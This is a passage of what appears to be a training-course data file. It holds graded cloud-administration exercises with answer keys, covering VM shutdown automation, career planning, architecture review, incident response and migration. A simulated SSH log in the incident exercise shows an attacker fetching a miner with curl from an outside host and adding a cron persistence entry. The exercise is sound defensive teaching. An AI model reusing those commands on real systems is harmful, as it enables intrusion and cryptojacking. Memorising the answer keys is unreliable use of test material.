          { id: "nosub", label: "It never sets the subscription, so it runs against whatever was selected last." },
          { id: "noerror", label: "It has no error handling and no log of what it stopped, and reports Done whatever happened." },
          { id: "loop", label: "A foreach loop cannot be used with Stop-AzVM." },
          { id: "output", label: "Write-Output is not allowed in an automation script." },
        ],
        answer: ["nofilter", "nosub", "noerror"],
        explanation:
          "Lessons 1 to 3: filter by tag before you act, choose the subscription before anything runs, and handle and report errors. A foreach loop with Stop-AzVM is exactly the right pattern, and Write-Output is how a run keeps its record.",
      },
      {
        id: "filter",
        kind: "table",
        lesson: 2,
        prompt: "With the filter Where-Object { $_.Tags['environment'] -eq 'dev' } (PowerShell compares strings without regard to case by default), what does the script do to each VM? Pick the result.",
        columns: ["Result"],
        rows: [
          { id: "r1", label: "vm-dev-api (running, environment=dev)", cells: [{ id: "r1c1", column: "Result" }] },
          { id: "r2", label: "vm-prod-web (running, environment=prod)", cells: [{ id: "r2c1", column: "Result" }] },
          { id: "r3", label: "vm-lab-01 (running, no tags)", cells: [{ id: "r3c1", column: "Result" }] },
          { id: "r4", label: "vm-dev-old (already deallocated, environment=dev)", cells: [{ id: "r4c1", column: "Result" }] },
        ],
        options: [
          { id: "stop", label: "Selected and stopped" },
          { id: "skip", label: "Selected, but should be skipped as already deallocated" },
          { id: "left", label: "Not selected: left running" },
          { id: "delete", label: "Selected and deleted" },
        ],
        answer: { r1c1: "stop", r2c1: "left", r3c1: "left", r4c1: "skip" },
        explanation:
          "Lessons 2 and 3: the tag filter picks only environment=dev, so production and the untagged VM are left alone. vm-dev-old matches the filter but is already deallocated, so a safe-to-run-twice script checks the state first and skips it instead of failing. Note the filter does not match spellings such as development, so agree on tag values.",
      },
      {
        id: "deallocate",
        kind: "single",
        lesson: 1,
        prompt: "A developer proposes to save money by running shutdown from inside each VM's operating system. Will that stop the compute charge?",
        options: [
          { id: "a", label: "No. The VM stays allocated and billed for compute. Deallocate it instead: Stop-AzVM deallocates by default, and in the CLI use az vm deallocate, not az vm stop." },
          { id: "b", label: "Yes. Once the operating system is off, nothing is billed for the VM." },
          { id: "c", label: "Yes, but only on weekends." },
          { id: "d", label: "No. Only deleting the VM stops the charge." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: stopping a VM from inside its operating system leaves it allocated and billed for compute, while a deallocated VM releases the compute. Stop-AzVM deallocates by default; az vm stop does not.",
      },
      {
        id: "errors",
        kind: "single",
        lesson: 3,
        prompt: "One VM fails to stop because of a lock. How should the script behave?",
        options: [
          { id: "a", label: "Use -ErrorAction Stop (or $ErrorActionPreference = 'Stop') so try/catch sees the error, log it for that VM, carry on with the others, and raise an error at the end listing the failures." },
          { id: "b", label: "Wrap the command in try/catch with no other change: a catch block always sees the error." },
          { id: "c", label: "Use -ErrorAction SilentlyContinue so the job never reports failures." },
          { id: "d", label: "Stop the whole script on the first failure and report nothing." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: many cmdlets raise non-terminating errors, so try/catch needs -ErrorAction Stop. For many independent VMs, continuing and listing the failures at the end is usually right, and hiding errors means the team never finds out.",
      },
      {
        id: "schedule",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps in order to run the script at 19:00 on weekdays without a stored password.",
        items: [
          { id: "link", label: "Link a weekday 19:00 schedule, with the right time zone, to the runbook" },
          { id: "identity", label: "Turn on a system-assigned managed identity for the Automation account" },
          { id: "alert", label: "Add an alert on failed runs and check the job history after the first scheduled run" },
          { id: "role", label: "Grant that identity Virtual Machine Contributor at the narrowest scope that works" },
          { id: "runbook", label: "Create the runbook that calls Connect-AzAccount -Identity, then the filter and loop" },
        ],
        answer: ["identity", "role", "runbook", "link", "alert"],
        explanation:
          "Lesson 4: the Automation account gets a managed identity, which gets a narrowly scoped role, the runbook signs in with Connect-AzAccount -Identity, the schedule is linked with its time zone and weekdays, and an alert plus a look at the job history catch a broken job.",
      },
      {
        id: "test",
        kind: "multi",
        lesson: 5,
        prompt: "Before the schedule is switched on, which tests should Sofia see? Choose all that apply.",
        options: [
          { id: "whatif", label: "Run with -WhatIf and read the list of VMs it would deallocate" },
          { id: "nonprod", label: "Run it for real on throw-away VMs in a non-production resource group, including VMs that must not match" },
          { id: "twice", label: "Run it twice in a row and confirm the second run changes nothing and reports no errors" },
          { id: "identity", label: "Test with the automation identity, not an Owner account, and confirm the right VMs are deallocated and the others still run" },
          { id: "prod", label: "Test it first in production, because it is only a stop command" },
        ],
        answer: ["whatif", "nonprod", "twice", "identity"],
        explanation:
          "Lesson 5: preview with -WhatIf, test on throw-away VMs including the edge cases, check the result and not just the exit code, test the second run, and test the identity the script will really use. Testing in production because it is only a stop command is a listed mistake.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-certification-and-career-readiness",
    slug: "plan-a-cloud-career-path",
    ticket: {
      id: "REQ-3092",
      title: "Plan Your Cloud Career Path",
      priority: "Normal",
      from: "Grace Liu, HR Coordinator",
      request:
        "We would like to hire a junior cloud administrator and need to know what skills to ask for. You have just finished the cloud path and are applying for this kind of role yourself, so please turn what you know into a plan: which certification to aim for, how to study it, what to build for a portfolio and what to expect in the interview.",
      requirements: [
        "Use the evidence on this page: Grace's note, the exam skills outline, your self-rating and the draft portfolio repository.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Grace's note",
        kind: "email",
        body:
          "Subject: Junior cloud administrator\n\nHi,\nThe job advert will go out next week. We use Azure. I have seen AZ-900, AZ-104 and SAA-C03 mentioned and I do not know which one matters. I would also like to know what a good candidate would show us besides a certificate, and how the interview will test them. Please keep it plain.\nThanks, Grace",
      },
      {
        id: "outline",
        title: "Exam skills outline (domains and weightings, example figures)",
        kind: "table",
        body:
          "Domain | Weighting\nManage identities and governance | 20-25%\nImplement and manage storage | 15-20%\nDeploy and manage compute resources | 20-25%\nImplement and manage virtual networking | 15-20%\nMonitor and maintain resources | 10-15%\n\nThese figures are examples. Always use the current outline on the provider's certification page.",
      },
      {
        id: "selfrating",
        title: "Your self-rating against the outline",
        kind: "table",
        body:
          "Task | Confidence | Lab done\nCreate and assign a custom role | Partly | No\nConfigure a storage account | Can do | Yes\nConfigure a network security group | Partly | No\nSet up an alert on a metric | No | No",
      },
      {
        id: "repo",
        title: "Draft portfolio repository",
        kind: "log",
        body:
          "$ git status\nChanges to be committed:\n  new file:   README.md\n  new file:   main.bicep\n  new file:   parameters.json\n  new file:   .env\n\n$ cat parameters.json\n{ \"adminPassword\": { \"value\": \"Winter2026!\" }, \"subscriptionId\": { \"value\": \"(a real subscription id)\" } }",
      },
    ],
    parts: [
      {
        id: "which-cert",
        kind: "single",
        lesson: 1,
        prompt: "Grace asks which certification matches a junior cloud administrator job at an Azure company. Which is the closest match?",
        options: [
          { id: "a", label: "AZ-104, Azure Administrator Associate" },
          { id: "b", label: "SAA-C03 only, because it is the most popular" },
          { id: "c", label: "Several fundamentals badges and nothing else" },
          { id: "d", label: "No certification, because exams never matter" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: AZ-104 is the closest match to a cloud administrator role (identity, governance, storage, compute, networking and monitoring). Pick the exam that matches the job and the provider the employer uses, not the one that is simply popular.",
      },
      {
        id: "cert-truths",
        kind: "multi",
        lesson: 1,
        prompt: "Which statements about certifications are true? Choose all that apply.",
        options: [
          { id: "proves", label: "A certification shows you studied a defined set of skills; labs and projects show practical ability" },
          { id: "expire", label: "Most certifications expire and need renewing, so check the current rules" },
          { id: "start", label: "AZ-900 is a sensible first step but rarely enough for an administrator job on its own" },
          { id: "dumps", label: "Memorising practice-dump answers is a good way to pass" },
          { id: "forever", label: "A certification never needs renewing" },
        ],
        answer: ["proves", "expire", "start"],
        explanation:
          "Lesson 1: a certification shows you studied, most expire, and fundamentals are a start rather than the finish. Practice dumps go against exam rules and fail you in interviews.",
      },
      {
        id: "weights",
        kind: "single",
        lesson: 2,
        prompt: "Using the outline, you have two weeks of study time left and four domains to cover. How should you split your time?",
        options: [
          { id: "a", label: "Roughly by weighting, with most effort on the lines you rated partly or no" },
          { id: "b", label: "Equal time for every domain, whatever the weighting" },
          { id: "c", label: "Only the topics you find most interesting" },
          { id: "d", label: "Only the domain you already do well, to build confidence" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a domain worth 20 to 25 percent deserves roughly that share of your time, and the weakest lines (partly or no) need the most work. Studying what is interesting instead of what is weighted is a common mistake.",
      },
      {
        id: "verbs",
        kind: "table",
        lesson: 2,
        prompt: "The outline's verbs tell you the depth expected. Match each verb to what it means for your study.",
        columns: ["What you need to be able to do"],
        rows: [
          { id: "describe", label: "Describe", cells: [{ id: "describe-c", column: "What you need to be able to do" }] },
          { id: "configure", label: "Configure", cells: [{ id: "configure-c", column: "What you need to be able to do" }] },
        ],
        options: [
          { id: "idea", label: "Know the idea and explain it" },
          { id: "do", label: "Be able to do it yourself, in practice" },
          { id: "skip", label: "Skip it, it will not be tested" },
        ],
        answer: { "describe-c": "idea", "configure-c": "do" },
        explanation:
          "Lesson 2: \"describe\" means knowing the idea, \"configure\" means you must be able to do it. Ignoring the verbs and learning only definitions leaves you unready for the hands-on tasks.",
      },
      {
        id: "lab-order",
        kind: "order",
        lesson: 3,
        prompt: "You are about to start a hands-on lab in a trial account. Put the steps in a sensible order.",
        items: [
          { id: "teardown", label: "Delete the resource group and check nothing remains" },
          { id: "build", label: "Build the lab, ideally from a template so it can be repeated" },
          { id: "budget", label: "Create a budget and an alert" },
          { id: "note", label: "Write a short note on what you built and what went wrong" },
        ],
        answer: ["budget", "build", "note", "teardown"],
        explanation:
          "Lesson 3: set a budget alert before you build anything, build repeatably, write up what you learned while it is fresh, then tear it down and check nothing is left running.",
      },
      {
        id: "interview",
        kind: "single",
        lesson: 4,
        prompt: "In an interview you are asked: \"A VM cannot reach the internet. What do you do?\" Which answer shows the best method?",
        options: [
          { id: "a", label: "Check the VM is running with an address, then outbound security rules, routes or a firewall in the path, then DNS, then test from inside and read the logs" },
          { id: "b", label: "Reboot it and hope" },
          { id: "c", label: "Say it is the provider's fault" },
          { id: "d", label: "Delete the VM and build a new one without looking at the cause" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: scenario questions test a method: clarify, check the likely causes from simple to complex, and say what you would look at. Jumping to a fix without checking basics is a common mistake.",
      },
      {
        id: "repo-problems",
        kind: "multi",
        lesson: 5,
        prompt: "Look at the draft portfolio repository. Which problems must be fixed before it is made public? Choose all that apply.",
        options: [
          { id: "password", label: "parameters.json holds a real-looking admin password" },
          { id: "subid", label: "parameters.json holds a real subscription ID" },
          { id: "env", label: ".env is staged and may hold keys; it belongs in .gitignore" },
          { id: "readme", label: "Having a README.md is a problem" },
          { id: "bicep", label: "Including main.bicep is a problem" },
        ],
        answer: ["password", "subid", "env"],
        explanation:
          "Lesson 5: never publish secrets or real subscription IDs. Use an example parameter file and a .gitignore, and check `git status` and `git diff --staged` before each push. The README and the template are exactly what a portfolio needs.",
      },
      {
        id: "design-first",
        kind: "single",
        lesson: 6,
        prompt: "Later, for an architect role, you are asked in a system-design interview to \"design a highly available web application\". What should you do first?",
        options: [
          { id: "a", label: "Ask about requirements: users, availability target, data location, budget, acceptable recovery time" },
          { id: "b", label: "Draw the largest design you can, with as many services as possible" },
          { id: "c", label: "Name one service and defend it whatever is asked" },
          { id: "d", label: "Wait for the interviewer to bring up security and cost" },
        ],
        answer: "a",
        explanation:
          "Lesson 6: clarify requirements first, state assumptions, start simple, then cover failures, security and cost. Jumping straight to a diagram, or naming many services without a reason, is the common mistake.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "well-architected-design",
    slug: "review-an-existing-architecture",
    ticket: {
      id: "REQ-3058",
      title: "Review an Existing Architecture",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "A contractor gave us this design for the new customer order portal. Is it any good? Please review it against the well-architected pillars, find the biggest risks, suggest fixes and tell me what to do first.",
      requirements: [
        "Use the evidence on this page: Marcus's requirements, the contractor's design and the cost estimate.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "reqs",
        title: "Requirements from Marcus",
        kind: "email",
        body:
          "Subject: Order portal requirements\n\nHi,\nThe portal takes customer orders all day and the shop makes most of its money through it. We can tolerate about an hour of downtime in a bad month, not days. We can lose at most 15 minutes of orders. It holds customer names, addresses and order history. The budget is modest, so I do not want to pay for things we do not need. Two of us run it, and neither is a cloud specialist.\nThanks, Marcus",
      },
      {
        id: "design",
        title: "The contractor's design (three-tier)",
        kind: "table",
        body:
          "Tier | What the design says\nWeb | One VM (Standard_D4s_v5) with a public IP, in subnet snet-all, zone 1\nApp | One VM in the same subnet snet-all, zone 1, public IP for \"easy admin\"\nData | SQL Server installed on one VM in snet-all, zone 1, public IP, backups never restored\nSecrets | Database password stored in the app's web.config file\nAccess | RDP open to * on every VM, shared admin account\nMonitoring | None. \"We will notice if it stops.\"\nDeployment | Built by hand in the portal; no template\nTest and dev | Copies of the same three VMs run 24/7",
      },
      {
        id: "cost",
        title: "Monthly cost estimate (planning figures, not real prices)",
        kind: "table",
        body:
          "Item | Share of estimate\nProduction VMs (3) | 45%\nTest and dev VMs (3), running all day and night | 40%\nStorage and backups | 10%\nEverything else | 5%",
      },
    ],
    parts: [
      {
        id: "pillars",
        kind: "table",
        lesson: 1,
        prompt: "Match each finding to the Azure Well-Architected pillar it mainly belongs to.",
        columns: ["Pillar"],
        rows: [
          { id: "single", label: "One database VM in one zone", cells: [{ id: "single", column: "Pillar" }] },
          { id: "rdp", label: "RDP open to the internet on every VM", cells: [{ id: "rdp", column: "Pillar" }] },
          { id: "devvm", label: "Dev and test VMs run all night", cells: [{ id: "devvm", column: "Pillar" }] },
          { id: "manual", label: "Everything built by hand and no monitoring", cells: [{ id: "manual", column: "Pillar" }] },
        ],
        options: [
          { id: "rel", label: "Reliability" },
          { id: "sec", label: "Security" },
          { id: "cost", label: "Cost Optimization" },
          { id: "ops", label: "Operational Excellence" },
          { id: "perf", label: "Performance Efficiency" },
        ],
        answer: { single: "rel", rdp: "sec", devvm: "cost", manual: "ops" },
        explanation:
          "Lesson 1: the Azure framework has five pillars: Reliability, Security, Cost Optimization, Operational Excellence and Performance Efficiency. AWS adds a sixth, Sustainability.",
      },
      {
        id: "requirements",
        kind: "single",
        lesson: 1,
        prompt: "Why does the review start from Marcus's written requirements rather than the contractor's diagram?",
        options: [
          { id: "a", label: "Without stated availability, recovery, data and budget needs there is nothing to judge a design against." },
          { id: "b", label: "Because the framework says every workload needs 99.99% availability." },
          { id: "c", label: "Because the contractor's diagram is never trustworthy." },
          { id: "d", label: "Because requirements are only needed for AWS reviews." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: good design starts from requirements such as acceptable downtime, data sensitivity and budget. A review without them makes everything look fine, and not every workload needs the highest availability because each step costs more.",
      },
      {
        id: "reliability",
        kind: "multi",
        lesson: 2,
        prompt: "Which changes fix the reliability findings, given about an hour of downtime and 15 minutes of data loss at most? Choose all that apply.",
        options: [
          { id: "zones", label: "Run web and app instances in two or more availability zones behind a load balancer" },
          { id: "db", label: "Use a managed database with zone redundancy (or a replica) and automatic backups" },
          { id: "restore", label: "Test restoring a backup and check it meets the 15 minute recovery point" },
          { id: "autoscale", label: "Add health probes and autoscale rules so failed or overloaded instances are replaced or added" },
          { id: "bigger", label: "Make the single database VM bigger" },
          { id: "tworegions", label: "Build a full active-active copy in a second region straight away" },
        ],
        answer: ["zones", "db", "restore", "autoscale"],
        explanation:
          "Lesson 2: remove single points of failure with zones and redundancy, set RTO and RPO and actually test recovery, and design for failure with probes and scaling. A bigger VM is still one VM (scale up does not remove a single point of failure), and a second region is only justified when the requirements demand it. Marcus's targets do not.",
      },
      {
        id: "security",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes fix the security findings? Choose all that apply.",
        options: [
          { id: "ips", label: "Remove the public IPs from the app and database VMs and close RDP to the internet" },
          { id: "segment", label: "Put each tier in its own subnet with NSGs allowing only the traffic it needs" },
          { id: "kv", label: "Keep the database password in Key Vault and use a managed identity instead of web.config" },
          { id: "mfa", label: "Give each administrator their own account with MFA instead of the shared one" },
          { id: "rename", label: "Rename the shared admin account to something less obvious" },
          { id: "nsgonly", label: "Rely on the provider's security: shared responsibility means it covers the VMs" },
        ],
        answer: ["ips", "segment", "kv", "mfa"],
        explanation:
          "Lesson 3: use least privilege, defense in depth and no public management ports, keep secrets in a vault and use managed identities, and protect administrators with MFA. Renaming an account is obscurity, and under shared responsibility the customer secures the guest OS, network rules and identities.",
      },
      {
        id: "cost",
        kind: "single",
        lesson: 3,
        prompt: "Looking at the cost estimate, which saving does the design most clearly allow without touching reliability or security?",
        options: [
          { id: "a", label: "Shut down or auto-shutdown the test and dev VMs outside office hours, since they are 40% of the estimate." },
          { id: "b", label: "Drop the backups from the design." },
          { id: "c", label: "Cut production to one VM and accept the downtime." },
          { id: "d", label: "Move production to the cheapest VM size with no testing." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: turn off what is not needed and scale to demand. Test and dev VMs running 24/7 are 40% of the estimate, and shutting them down overnight and at weekends costs nothing in production reliability. Removing backups or redundancy trades away requirements Marcus gave.",
      },
      {
        id: "ops",
        kind: "multi",
        lesson: 4,
        prompt: "Which operational excellence changes does the design need? Choose all that apply.",
        options: [
          { id: "iac", label: "Define the environment in a Bicep or Terraform template and deploy it through a pipeline" },
          { id: "whatif", label: "Preview changes before applying them, for example with a what-if" },
          { id: "alerts", label: "Collect logs and metrics and alert on symptoms users feel, such as errors and slow responses, with a named owner" },
          { id: "runbook", label: "Write runbooks for the likely failures and record who is on call" },
          { id: "portal", label: "Keep building changes by hand in the portal and document the clicks afterwards" },
          { id: "monitoring", label: "Rely on the team to notice when it stops" },
        ],
        answer: ["iac", "whatif", "alerts", "runbook"],
        explanation:
          "Lesson 4: automate with infrastructure as code, make small reviewed changes, observe with alerts that someone owns, and prepare runbooks. Manual setups cause drift, and no monitoring means customers find outages before the team does.",
      },
      {
        id: "priority",
        kind: "order",
        lesson: 5,
        prompt: "Rank these fixes in a sensible order for the backlog: high-risk and cheap first.",
        items: [
          { id: "iac", label: "Rebuild from a template and add a deployment pipeline" },
          { id: "devshut", label: "Auto-shutdown the dev and test VMs overnight" },
          { id: "zones", label: "Spread web and app tiers over zones behind a load balancer" },
          { id: "ips", label: "Close public RDP and remove public IPs from the app and database VMs" },
          { id: "db", label: "Move the database to a managed, zone-redundant service and test a restore" },
        ],
        answer: ["ips", "db", "zones", "devshut", "iac"],
        explanation:
          "Lesson 5: rank by risk and effort. Closing public management ports is high risk and quick, so it comes first. The single, untested database is next because it threatens the data and the recovery targets, then removing the other single points of failure. Auto-shutdown is cheap but lower risk, and a full rebuild from a template is valuable but the biggest piece of work. The owner decides what to accept, and the decision is recorded.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-incident-response",
    slug: "respond-to-a-compromised-vm",
    ticket: {
      id: "INC-3057",
      title: "Respond to a Compromised VM",
      priority: "Critical",
      from: "Nina Haas, Security Analyst",
      request:
        "Defender for Cloud has raised a cryptomining alert on a production VM. I need you to contain it without destroying evidence, deal with any exposed credentials, work out how the attacker got in and help me write the incident report. What do we do, and in what order?",
      requirements: [
        "Use the evidence on this page: the alert, the Activity log, the copy of the SSH log and the VM facts.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "alert",
        title: "Defender for Cloud alert",
        kind: "log",
        body:
          "Severity: High\nAlert: Suspicious process executed (possible cryptocurrency miner)\nResource: vm-web-01 (rg-prod, UK South)\nDetected: 2027-01-14 09:14 UTC\nDetail: process \"kworker-x\" using 98% CPU since 2027-01-12; outbound connections to a mining pool on port 3333\nStatus: New",
      },
      {
        id: "vm",
        title: "What we know about vm-web-01",
        kind: "table",
        body:
          "Item | Value\nPurpose | Public web server for the retail site\nNetwork interface | vm-web-01-nic in vnet-prod, private address 10.20.1.4\nNSG on the subnet | nsg-web\nIdentity | System-assigned managed identity with Reader on rg-prod and Key Vault Secrets User on kv-prod\nDisks | One managed OS disk, one managed data disk\nActivity log retention | 90 days (default)",
      },
      {
        id: "activity",
        title: "Activity log for rg-prod (last 10 days)",
        kind: "log",
        body:
          "$ az monitor activity-log list --resource-group rg-prod --offset 10d --query \"[].{time:eventTimestamp, who:caller, op:operationName.value}\" -o table\n\nTime (UTC)            Who                    Operation\n--------------------  ---------------------  ----------------------------------------------------\n2027-01-04 16:20:41   alex@example.com       Microsoft.Network/networkSecurityGroups/securityRules/write\n2027-01-04 16:21:03   alex@example.com       Microsoft.Network/networkSecurityGroups/write\n2027-01-08 11:02:10   priya@example.com      Microsoft.Compute/virtualMachines/extensions/write\n\nThe 2027-01-04 rule was named allow-ssh-any: Allow, Inbound, TCP 22, source *, on nsg-web. Alex's ticket said \"temporary, for a vendor\". It was never removed.",
      },
      {
        id: "authlog",
        title: "SSH log read from a snapshot copy",
        kind: "log",
        body:
          "(read on an isolated analysis VM from a disk made from the snapshot)\n\n2027-01-11 23:58:02 sshd: Failed password for admin from 198.51.100.77 port 50112\n2027-01-11 23:58:04 sshd: Failed password for admin from 198.51.100.77 port 50118\n... (1,840 more failures, same source address) ...\n2027-01-12 02:14:19 sshd: Accepted password for azureuser from 198.51.100.77 port 52204\n2027-01-12 02:15:40 sudo: azureuser : COMMAND=/usr/bin/curl -o /tmp/kworker-x http://203.0.113.50/x\n2027-01-12 02:16:02 cron: (azureuser) added a crontab entry that starts /tmp/kworker-x every reboot",
      },
    ],
    parts: [
      {
        id: "contain",
        kind: "single",
        lesson: 3,
        prompt: "The miner is still running. Which first containment action fits the lessons best?",
        options: [
          { id: "a", label: "Attach a deny-all quarantine NSG to the VM's network interface, leaving the VM running." },
          { id: "b", label: "Delete the VM and its disks so the miner stops for good." },
          { id: "c", label: "Restart the VM so the miner process is cleared." },
          { id: "d", label: "Log in to the VM and delete the kworker-x file." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: prefer isolation over deletion and restricting over shutting down. A deny-all quarantine NSG on the network interface cuts the attacker and the mining pool off while keeping memory, processes and the disk intact for investigation. Deleting or restarting destroys evidence, and logging in to clean up changes timestamps and hides the cause.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 1,
        prompt: "Put the response in a sensible order for the first day.",
        items: [
          { id: "review", label: "Hold a blameless post-incident review and write the report with owners and due dates" },
          { id: "rebuild", label: "Rebuild the VM from a known-good image or template" },
          { id: "creds", label: "Revoke sessions and rotate the credentials the VM could reach" },
          { id: "triage", label: "Triage the alert and start the timeline with a named incident lead" },
          { id: "snapshot", label: "Snapshot the disks and export the logs into locked-down storage" },
          { id: "isolate", label: "Isolate the VM with the quarantine NSG" },
        ],
        answer: ["triage", "isolate", "snapshot", "creds", "rebuild", "review"],
        explanation:
          "Lessons 1 to 5: detect and triage first, then contain, preserve evidence before anything changes the disks, deal with the credentials, eradicate and recover by rebuilding rather than cleaning, and finish with the blameless review. Keep the timeline from the first minute.",
      },
      {
        id: "evidence",
        kind: "multi",
        lesson: 4,
        prompt: "Which actions preserve evidence properly? Choose all that apply.",
        options: [
          { id: "snap", label: "Snapshot the OS and data disks, tagged with the incident number" },
          { id: "store", label: "Copy snapshots and exported logs to a separate, locked-down subscription with immutable storage" },
          { id: "hash", label: "Record a SHA-256 hash and who collected each file, and when" },
          { id: "copy", label: "Analyse a disk made from the snapshot on a clean, isolated VM" },
          { id: "browse", label: "Log in to vm-web-01 and browse around to see what changed" },
          { id: "rebuildfirst", label: "Rebuild the VM first, then take the snapshots" },
        ],
        answer: ["snap", "store", "hash", "copy"],
        explanation:
          "Lesson 4: snapshot before changing anything, store copies where the compromised identity cannot reach them, keep a chain of custody with hashes, and work on copies. Browsing the original changes timestamps and may run attacker tools, and rebuilding first destroys what you wanted to keep.",
      },
      {
        id: "logs",
        kind: "table",
        lesson: 6,
        prompt: "Nina wants answers from the logs. Match each question to the table or source that holds the answer.",
        columns: ["Where to look"],
        rows: [
          { id: "q1", label: "Who changed the NSG rule on 2027-01-04?", cells: [{ id: "q1", column: "Where to look" }] },
          { id: "q2", label: "Which Entra accounts signed in from an unfamiliar IP address?", cells: [{ id: "q2", column: "Where to look" }] },
          { id: "q3", label: "Was a new credential added to an app registration or a role assigned in Entra ID?", cells: [{ id: "q3", column: "Where to look" }] },
        ],
        options: [
          { id: "activity", label: "AzureActivity (subscription activity log)" },
          { id: "signin", label: "SigninLogs" },
          { id: "audit", label: "AuditLogs" },
          { id: "disk", label: "A snapshot of the data disk" },
        ],
        answer: { q1: "activity", q2: "signin", q3: "audit" },
        explanation:
          "Lesson 6: AzureActivity is the control-plane record of who changed Azure resources, SigninLogs holds Entra sign-ins, and AuditLogs holds changes inside Entra ID such as credentials, roles and consent. Remember that non-interactive and service principal sign-ins sit in other tables.",
      },
      {
        id: "entry",
        kind: "single",
        lesson: 5,
        prompt: "What is the most likely root cause, going by the Activity log and the SSH log?",
        options: [
          { id: "a", label: "An NSG rule left open to SSH from any address, and a password that was guessed after thousands of attempts." },
          { id: "b", label: "A phished administrator account in Microsoft Entra ID." },
          { id: "c", label: "A vulnerability in the Azure platform itself." },
          { id: "d", label: "The managed identity's secret was leaked in a Git repository." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: the root cause is how they got in and why that was possible. allow-ssh-any (TCP 22 from *) was added on 2027-01-04 and never removed, and the SSH log shows over a thousand failed passwords from one address followed by a success. A managed identity has no secret to leak, and nothing shows a platform fault or a phish.",
      },
      {
        id: "identity",
        kind: "multi",
        lesson: 7,
        prompt: "The VM's managed identity can read secrets in kv-prod. Which actions deal with the identity side of the incident? Choose all that apply.",
        options: [
          { id: "rotate", label: "Rotate the secrets in kv-prod that the identity could read, and the passwords or keys held in them" },
          { id: "roles", label: "Review and remove role assignments the VM's identity does not need" },
          { id: "revoke", label: "Revoke sign-in sessions and check for added MFA methods for any user the attacker could have used" },
          { id: "persist", label: "Look for persistence: new users, keys, role assignments and the cron entry" },
          { id: "passwordonly", label: "Reset only the administrator password and close the alert" },
          { id: "deletekey", label: "Delete a leaked AWS access key straight away so it vanishes from the logs" },
        ],
        answer: ["rotate", "roles", "revoke", "persist"],
        explanation:
          "Lessons 3 and 7: assume everything the VM's identity could read is exposed and rotate it, remove unneeded roles, revoke sessions and check MFA methods, and hunt for persistence. A password reset alone leaves tokens, keys and sessions alive, and deactivating an access key is better than deleting it because its ID stays visible in the logs.",
      },
      {
        id: "dwell",
        kind: "single",
        lesson: 5,
        prompt: "Using the alert and the SSH log, what is the dwell time between the first successful malicious login and the detection?",
        options: [
          { id: "a", label: "About 2 days 7 hours (2027-01-12 02:14 to 2027-01-14 09:14 UTC)" },
          { id: "b", label: "About 7 hours (the same day)" },
          { id: "c", label: "About 3 days 10 hours (from the first failed password)" },
          { id: "d", label: "About 10 days (the Activity log window)" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: dwell time is the gap between the first malicious activity and its detection. The attacker got in at 02:14 UTC on 12 January and the alert came at 09:14 UTC on 14 January, which is 2 days and 7 hours. A good review asks why 1,840 failed logins raised no alert.",
      },
      {
        id: "action",
        kind: "single",
        lesson: 5,
        prompt: "Which action item belongs in the report?",
        options: [
          { id: "a", label: "Remove allow-ssh-any, turn off password logins, and alert on repeated failures. Owner: Priya Raman. Due: 2027-01-21." },
          { id: "b", label: "Everyone should be more careful with firewall rules." },
          { id: "c", label: "Alex is to be disciplined for opening port 22." },
          { id: "d", label: "Improve security." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a blameless review fixes systems and processes, and every action has an owner and a due date. Blaming a person makes people hide the next problem, and vague advice with no owner changes nothing.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-migration-strategies",
    slug: "plan-the-first-migration-wave",
    ticket: {
      id: "REQ-3059",
      title: "Plan the First Migration Wave",
      priority: "High",
      from: "Hannah Brooks, Operations Director",
      request:
        "The lease on the Leeds server room ends on 31 March. Which servers should we move first, and what happens if it goes wrong? I need a first wave of five servers, a cutover plan with a rollback, and a straight answer on how we move the databases.",
      requirements: [
        "Use the evidence on this page: Hannah's note, the discovery inventory and the data sizes.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: Leeds server room\n\nHi,\nWe must be out of the Leeds room by 31 March. The landing zone has not been built yet, but I would like servers moving next week. I do not want the order system touched until we have practised. Payroll must stay on a server we control in the UK. The old wiki has not been opened for ages. Whatever we do, I want to be able to go back if it fails.\nThanks, Hannah",
      },
      {
        id: "inventory",
        title: "Discovery inventory (appliance ran for 3 days)",
        kind: "table",
        body:
          "Server | What it does | Users | Talks to | Notes\nTEST01 | Test web server | 0 | nothing | Rebuilt monthly\nBUILD01 | Build server | 4 developers | nothing | Windows Server 2022\nDOCS01 | Internal docs tool | 20 | nothing | Windows Server 2022\nINTRA01 | Staff intranet | 150 | nothing | Windows Server 2019\nREPORT01 | Reporting tool | 6 | nothing | Runs a heavy report on the 1st of every month\nORDERS-APP | Order system app tier | 40 | ORDERS-SQL | Business-critical\nORDERS-SQL | SQL Server 2014 for orders | 40 | ORDERS-APP | Out of support, 600 GB, always busy\nMAIL01 | On-premises mail server | 150 | everything | Vendor offers a hosted version\nPAY01 | Payroll | 5 | nothing | Must stay in the UK on hardware we control\nWIKI01 | Old wiki | 0 | nothing | No sign-in for 14 months",
      },
      {
        id: "data",
        title: "Data to move",
        kind: "table",
        body:
